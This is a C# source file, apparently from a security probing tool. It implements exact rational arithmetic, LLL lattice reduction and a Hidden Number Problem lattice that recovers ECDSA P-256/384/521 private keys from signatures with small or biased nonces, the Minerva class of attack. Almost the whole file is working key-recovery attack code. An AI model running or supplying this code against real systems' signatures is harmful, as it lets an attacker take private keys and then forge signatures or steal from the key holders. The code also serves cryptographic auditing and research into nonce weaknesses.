using System;
using System.Collections.Generic;
using System.Numerics;

namespace probe.Core
{
    /// <summary>Exact arbitrary-precision rational (numerator / denominator, normalized).</summary>
    internal readonly struct BigRational
    {
        public readonly BigInteger Num;
        public readonly BigInteger Den; // always positive

        public BigRational(BigInteger num, BigInteger den)
        {
            if (den.Sign == 0)
            {
                throw new DivideByZeroException("Rational denominator is zero.");
            }

            if (den.Sign < 0)
            {
                num = -num;
                den = -den;
            }

            BigInteger g = BigInteger.GreatestCommonDivisor(num, den);
            if (g.Sign != 0 && g != BigInteger.One)
            {
                num /= g;
                den /= g;
            }

            Num = num;
            Den = den;
        }

        public static BigRational From(BigInteger n) => new(n, BigInteger.One);

        public static BigRational operator +(BigRational a, BigRational b) => new(a.Num * b.Den + b.Num * a.Den, a.Den * b.Den);
        public static BigRational operator -(BigRational a, BigRational b) => new(a.Num * b.Den - b.Num * a.Den, a.Den * b.Den);
        public static BigRational operator *(BigRational a, BigRational b) => new(a.Num * b.Num, a.Den * b.Den);
        public static BigRational operator /(BigRational a, BigRational b) => new(a.Num * b.Den, a.Den * b.Num);
        public static BigRational operator -(BigRational a) => new(-a.Num, a.Den);

        public static bool operator <(BigRational a, BigRational b) => a.Num * b.Den < b.Num * a.Den;
        public static bool operator >(BigRational a, BigRational b) => a.Num * b.Den > b.Num * a.Den;
        public static bool operator <=(BigRational a, BigRational b) => a.Num * b.Den <= b.Num * a.Den;
        public static bool operator >=(BigRational a, BigRational b) => a.Num * b.Den >= b.Num * a.Den;
        public static bool operator ==(BigRational a, BigRational b) => a.Num * b.Den == b.Num * a.Den;
        public static bool operator !=(BigRational a, BigRational b) => !(a == b);

        public override bool Equals(object? obj) => obj is BigRational r && this == r;
        public override int GetHashCode() => HashCode.Combine(Num, Den);

        public BigRational Abs() => new(BigInteger.Abs(Num), Den);

        /// <summary>Rounds to the nearest integer (half away from zero).</summary>
        public BigInteger Round()
        {
            BigInteger q = BigInteger.DivRem(Num, Den, out BigInteger r);
            if (2 * BigInteger.Abs(r) >= Den)
            {
                q += Num.Sign >= 0 ? BigInteger.One : BigInteger.MinusOne;
            }

            return q;
        }
    }

    /// <summary>
    /// LLL lattice reduction over exact rational arithmetic, plus the Hidden Number Problem
    /// construction used to recover an ECDSA private key from signatures with small nonces
    /// (the Minerva / nonce-bias class of attack).
    /// </summary>
    public static class EcdsaLatticeAttack
    {
        /// <summary>
        /// Recovers a P-256/384/521 ECDSA private key from signatures whose nonces are small
        /// (k &lt; 2^nonceBits). Returns the key (big-endian) or null when recovery fails.
        /// </summary>
        public static byte[]? RecoverKeyFromSmallNonces(IReadOnlyList<EcdsaSignature> signatures, int nonceBits)
        {
            if (signatures.Count < 3)
            {
                return null;
            }

            BigInteger n = EcdsaSignatureParser.GetCurveOrder(signatures[0].Algorithm);
            if (n.IsZero)
            {
                return null;
            }

            BigInteger bound = BigInteger.One << nonceBits;
            int m = signatures.Count;
            int dimension = m + 2;

            // Lattice (rational): rows 0..m-1 carry n on the diagonal; row m carries
            // a_i = r_i*s_i^-1 and B/n; row m+1 carries b_i = h_i*s_i^-1 and B.
            var basis = new BigRational[dimension][];
            for (int i = 0; i < dimension; i++)
            {
                basis[i] = new BigRational[dimension];
                for (int j = 0; j < dimension; j++)
                {
                    basis[i][j] = BigRational.From(BigInteger.Zero);
                }
            }

            for (int i = 0; i < m; i++)
            {
                basis[i][i] = BigRational.From(n);
                BigInteger r = BigEndianToBigInteger(signatures[i].R);
                BigInteger s = BigEndianToBigInteger(signatures[i].S);
                BigInteger h = BigEndianToBigInteger(signatures[i].MessageHash);
                BigInteger sInv = BigInteger.ModPow(s, n - 2, n);
                basis[m][i] = BigRational.From(Mod(r * sInv, n));
                basis[m + 1][i] = BigRational.From(Mod(h * sInv, n));
            }

            basis[m][m] = new BigRational(bound, n);
            basis[m + 1][m + 1] = BigRational.From(bound);

            BigRational[][] reduced = Lll(basis);

            foreach (BigRational[] v in reduced)
            {
                // Target short vector is (k_1, ..., k_m, d*B/n, B), up to sign.
                if (v[dimension - 1].Abs() != BigRational.From(bound))
                {
                    continue;
                }

                BigInteger d = Mod((v[m] * BigRational.From(n) / BigRational.From(bound)).Round(), n);
                if (d.IsZero || d >= n)
                {
                    continue;
                }

                int length = (int)((n.GetBitLength() + 7) / 8);
                return ToBigEndian(d, length);
            }

            return null;
        }

        private static BigRational[][] Lll(BigRational[][] basis)
        {
            int n = basis.Length;
            var b = new BigRational[n][];
            for (int i = 0; i < n; i++)
            {
                b[i] = (BigRational[])basis[i].Clone();
            }

            int k = 1;
            while (k < n)
            {
                // Size reduction.
                for (int j = k - 1; j >= 0; j--)
                {
                    (BigRational[][] mu, BigRational[][] bStar) = GramSchmidt(b);
                    BigRational muj = mu[k][j];
                    if (muj.Abs() > new BigRational(BigInteger.One, 2))
                    {
                        BigRational q = BigRational.From(muj.Round());
                        for (int l = 0; l < b[k].Length; l++)
                        {
                            b[k][l] -= q * b[j][l];
                        }
                    }
                }

                // Lovász condition.
                (BigRational[][] mu2, BigRational[][] bStar2) = GramSchmidt(b);
                BigRational delta = new BigRational(3, 4);
                BigRational lhs = Dot(bStar2[k], bStar2[k]);
                BigRational rhs = (delta - mu2[k][k - 1] * mu2[k][k - 1]) * Dot(bStar2[k - 1], bStar2[k - 1]);

                if (lhs >= rhs)
                {
                    k++;
                }
                else
                {
                    (b[k], b[k - 1]) = (b[k - 1], b[k]);
                    k = Math.Max(k - 1, 1);
                }
            }

            return b;
        }

        private static (BigRational[][] Mu, BigRational[][] BStar) GramSchmidt(BigRational[][] b)
        {
            int n = b.Length;
            int dim = b[0].Length;
            var mu = new BigRational[n][];
            var bStar = new BigRational[n][];
            for (int i = 0; i < n; i++)
            {
                mu[i] = new BigRational[n];
                bStar[i] = (BigRational[])b[i].Clone();
                for (int j = 0; j < i; j++)
                {
                    BigRational denom = Dot(bStar[j], bStar[j]);
                    mu[i][j] = denom.Num.IsZero ? BigRational.From(BigInteger.Zero) : Dot(b[i], bStar[j]) / denom;
                    for (int l = 0; l < dim; l++)
                    {
                        bStar[i][l] -= mu[i][j] * bStar[j][l];
                    }
                }
            }

            return (mu, bStar);
        }

        private static BigRational Dot(BigRational[] a, BigRational[] b)
        {
            BigRational sum = BigRational.From(BigInteger.Zero);
            for (int i = 0; i < a.Length; i++)
            {
                sum += a[i] * b[i];
            }

            return sum;
        }

        private static BigInteger BigEndianToBigInteger(byte[] bytes) => new(bytes, isUnsigned: true, isBigEndian: true);

        private static byte[] ToBigEndian(BigInteger value, int length)
        {
            byte[] be = value.ToByteArray(isUnsigned: true, isBigEndian: true);
            byte[] result = new byte[length];
            int offset = length - be.Length;
            if (offset < 0)
            {
                Array.Copy(be, be.Length - length, result, 0, length);
            }
            else
            {
                Array.Copy(be, 0, result, offset, be.Length);
            }

            return result;
        }

        private static BigInteger Mod(BigInteger value, BigInteger n)
        {
            value %= n;
            return value.Sign < 0 ? value + n : value;
        }
    }
}
